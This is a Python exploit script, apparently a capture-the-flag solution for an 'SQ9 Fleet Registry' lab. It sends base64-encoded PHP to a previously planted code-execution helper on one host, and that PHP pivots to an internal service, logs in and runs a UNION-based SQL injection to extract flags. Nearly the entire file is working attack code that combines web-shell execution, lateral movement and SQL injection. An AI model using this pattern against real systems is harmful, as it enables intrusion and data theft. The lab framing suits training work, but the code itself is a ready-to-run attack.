#!/usr/bin/env python3
"""Read the SQ9 Fleet Registry flag through the previously obtained box1 PHP helper.

The script does not contain the lab password or a flag value. Provide the
service password confirmed in the lab and read from its entrypoint when prompted.
"""

import argparse
import base64
import getpass
import json
import os
import re

import requests


PHP = r'''
$host = '10.10.10.2';
function fleet_request($method, $path, $headers, $body) {
    global $host;
    $fp = fsockopen($host, 8080, $errno, $errstr, 4);
    if (!$fp) { throw new Exception("Fleet connection failed: $errstr"); }
    stream_set_timeout($fp, 5);
    $request = "$method $path HTTP/1.1\r\nHost: $host\r\n";
    foreach ($headers as $name => $value) { $request .= "$name: $value\r\n"; }
    if ($method === 'POST') { $request .= 'Content-Length: ' . strlen($body) . "\r\n"; }
    $request .= "Connection: close\r\n\r\n" . $body;
    fwrite($fp, $request);
    $response = stream_get_contents($fp);
    fclose($fp);
    return explode("\r\n\r\n", $response, 2) + ['', ''];
}
$user = base64_decode('__USER64__');
$password = base64_decode('__PASS64__');
$login_body = http_build_query(['username' => $user, 'password' => $password]);
[$headers, $body] = fleet_request(
    'POST', '/login', ['Content-Type' => 'application/x-www-form-urlencoded'], $login_body
);
if (!preg_match('/^Set-Cookie: ([^\r\n]*)/mi', $headers, $match)) {
    throw new Exception('Fleet login did not return a session cookie');
}
$cookie = explode(';', $match[1])[0];
$injection = "' UNION SELECT 0,flag,note,0,0,0 FROM waf_bypass_flags-- -";
$json = json_encode(['service' => $injection]);
[$headers, $body] = fleet_request(
    'POST', '/api/diagnostics',
    ['Cookie' => $cookie, 'Content-Type' => 'application/json'], $json
);
if (!preg_match('/^HTTP\/1\.[01] 200\b/', $headers)) {
    throw new Exception('Fleet diagnostics request failed: ' . strtok($headers, "\r\n"));
}
echo $body;
'''


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        '--box1', required=True,
        help='URL completa do helper PHP de box1, por exemplo http://IP/pb_exec.php',
    )
    parser.add_argument('--user', default='svc_waf', help='Usuário do Fleet Registry')
    args = parser.parse_args()
    password = os.environ.get('SQ9_FLEET_PASSWORD') or getpass.getpass('Senha do Fleet: ')
    snippet = (PHP.replace('__USER64__', base64.b64encode(args.user.encode()).decode())
               .replace('__PASS64__', base64.b64encode(password.encode()).decode()))
    response = requests.post(
        args.box1,
        data={'c': base64.b64encode(snippet.encode()).decode()},
        timeout=20,
    )
    response.raise_for_status()
    rows = json.loads(response.text)
    flags = [str(row.get('service_name', '')) for row in rows
             if re.fullmatch(r'THM\{[^}]+\}', str(row.get('service_name', '')))]
    if not flags:
        raise SystemExit('Nenhuma flag na resposta. Confira o login e a etapa anterior.')
    for flag in flags:
        print(flag)


if __name__ == '__main__':
    main()
